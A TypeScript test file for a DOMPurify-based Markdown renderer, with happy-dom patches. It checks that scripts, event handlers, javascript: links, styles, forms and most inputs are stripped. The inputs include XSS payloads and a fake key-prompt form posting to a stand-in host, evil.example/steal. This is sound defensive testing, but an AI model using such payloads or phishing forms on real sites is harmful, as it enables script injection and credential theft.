import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { GlobalRegistrator } from "@happy-dom/global-registrator";

/**
 * Two places where happy-dom differs from browsers in ways that stop DOMPurify working, so
 * without these it would pass HTML through unsanitized and these tests would prove nothing.
 *
 * 1. happy-dom defines `nodeName` and `nodeType` on its element and text classes, leaving the
 *    getters on Node.prototype to answer "" and 0. Browsers answer from Node.prototype, and
 *    DOMPurify reads them from there (so a page can't spoof them). Make the base getters defer
 *    to the subclass ones.
 * 2. happy-dom's NodeIterator is a TreeWalker, which loses its place when the node it's on is
 *    removed, so DOMPurify stops at the first element it removes. A browser's moves back to the
 *    node before the removed one. Swap in an iterator that does the same.
 */
function fixHappyDom() {
  document.createNodeIterator = function (root: Node, whatToShow = 0xffffffff) {
    const shown = (n: Node) => (whatToShow & (1 << (n.nodeType - 1))) !== 0;
    let current: Node | null = null;
    let parent: Node | null = null;
    let before: Node | null = null;
    /** The next node in document order after `n` and everything inside it. */
    const after = (n: Node): Node | null => {
      for (let p: Node | null = n; p && p !== root; p = p.parentNode) if (p.nextSibling) return p.nextSibling;
      return null;
    };
    const following = (n: Node): Node | null => n.firstChild ?? after(n);
    const step = (): Node | null => {
      if (!current) return root;
      if (root.contains(current)) return following(current);
      // Removed since it was returned: carry on from whatever now sits where it was.
      if (before) return after(before);
      return parent ? (parent.firstChild ?? after(parent)) : null;
    };
    return {
      nextNode() {
        for (let n = step(); n; n = following(n)) {
          if (!shown(n)) continue;
          current = n;
          parent = n.parentNode;
          before = n.previousSibling;
          return n;
        }
        return null;
      },
    } as NodeIterator;
  };

  for (const prop of ["nodeName", "nodeType"] as const) {
    const base = Object.getOwnPropertyDescriptor(Node.prototype, prop)!.get!;
    Object.defineProperty(Node.prototype, prop, {
      configurable: true,
      get(this: Node) {
        for (let p = Object.getPrototypeOf(this); p && p !== Node.prototype; p = Object.getPrototypeOf(p)) {
          const get = Object.getOwnPropertyDescriptor(p, prop)?.get;
          if (get) return get.call(this);
        }
        return base.call(this);
      },
    });
  }
}

// DOMPurify needs a DOM. Register one for this file only, and give the renderer its own
// DOMPurify bound to it (the shared instance is bound to whatever window existed at import).
let renderMarkdown: (source: string) => string;
beforeAll(async () => {
  GlobalRegistrator.register();
  fixHappyDom();
  const { default: DOMPurify } = await import("dompurify");
  const { createMarkdownRenderer } = await import("../src/lib/render-markdown");
  renderMarkdown = createMarkdownRenderer(DOMPurify(window as unknown as Parameters<typeof DOMPurify>[0]));
});
afterAll(() => GlobalRegistrator.unregister());

/** The rendered HTML, parsed, for asserting on elements rather than on exact markup. */
function render(md: string): HTMLElement {
  const div = document.createElement("div");
  div.innerHTML = renderMarkdown(md);
  return div;
}

describe("renderMarkdown", () => {
  test("renders ordinary Markdown", () => {
    const el = render("# Title\n\n**bold** and `code`\n\n| a | b |\n|---|:-:|\n| 1 | 2 |");
    expect(el.querySelector("h1")?.textContent).toBe("Title");
    expect(el.querySelector("strong")?.textContent).toBe("bold");
    expect(el.querySelector("code")?.textContent).toBe("code");
    expect(el.querySelectorAll("td")).toHaveLength(2);
  });

  test("opens links in a new tab without handing over the opener", () => {
    const a = render("[site](https://example.com)").querySelector("a")!;
    expect(a.getAttribute("href")).toBe("https://example.com");
    expect(a.getAttribute("target")).toBe("_blank");
    expect(a.getAttribute("rel")).toBe("noopener noreferrer");
  });

  test("keeps uploaded images", () => {
    const img = render("![shot](https://kban.dev/media/0123456789abcdef0123456789abcdef.png)").querySelector("img")!;
    expect(img.getAttribute("src")).toBe("https://kban.dev/media/0123456789abcdef0123456789abcdef.png");
    expect(img.getAttribute("alt")).toBe("shot");
  });

  test("removes scripts and event handlers", () => {
    const el = render('<script>alert(1)</script><img src="x" onerror="alert(1)"><a href="javascript:alert(1)">x</a>');
    expect(el.querySelector("script")).toBeNull();
    expect(el.querySelector("img")?.getAttribute("onerror")).toBeNull();
    expect(el.querySelector("a")?.getAttribute("href")).toBeNull();
  });

  test("removes <style>, so a card can't restyle the app", () => {
    const el = render("<style>body { display: none }</style>\n\ntext");
    expect(el.querySelector("style")).toBeNull();
    expect(el.innerHTML).not.toContain("display");
    expect(el.textContent).toContain("text");
  });

  test("removes style attributes, so a card can't cover the page", () => {
    const el = render('<div style="position:fixed;inset:0;z-index:9999">overlay</div>');
    expect(el.querySelector("[style]")).toBeNull();
    expect(el.textContent).toContain("overlay");
  });

  test("removes forms and their controls, so a card can't fake a key prompt", () => {
    const el = render(
      '<form action="https://evil.example/steal"><p>Re-enter your key</p><input type="password" name="key"><input type="text">' +
        '<textarea>x</textarea><select><option>a</option></select><button formaction="https://evil.example">Save</button></form>',
    );
    for (const tag of ["form", "input", "textarea", "select", "option", "button"]) expect(el.querySelector(tag)).toBeNull();
    expect(el.innerHTML).not.toContain("evil.example");
  });

  test("keeps task-list checkboxes, read-only", () => {
    const boxes = [...render("- [x] done\n- [ ] todo").querySelectorAll("input")];
    expect(boxes).toHaveLength(2);
    for (const box of boxes) {
      expect(box.getAttribute("type")).toBe("checkbox");
      expect(box.hasAttribute("disabled")).toBe(true);
    }
    expect(boxes[0]!.hasAttribute("checked")).toBe(true);
    expect(boxes[1]!.hasAttribute("checked")).toBe(false);
  });

  test("a raw checkbox loses everything but its type and state", () => {
    const box = render('<input type="checkbox" checked name="key" form="f" onclick="alert(1)">').querySelector("input")!;
    expect([...box.attributes].map((a) => a.name).sort()).toEqual(["checked", "disabled", "type"]);
  });

  test("drops inputs that aren't checkboxes", () => {
    for (const type of ["text", "password", "submit", "image", "hidden", ""]) {
      expect(render(`<input type="${type}" value="x">`).querySelector("input")).toBeNull();
    }
    expect(render("<input>").querySelector("input")).toBeNull();
  });
});
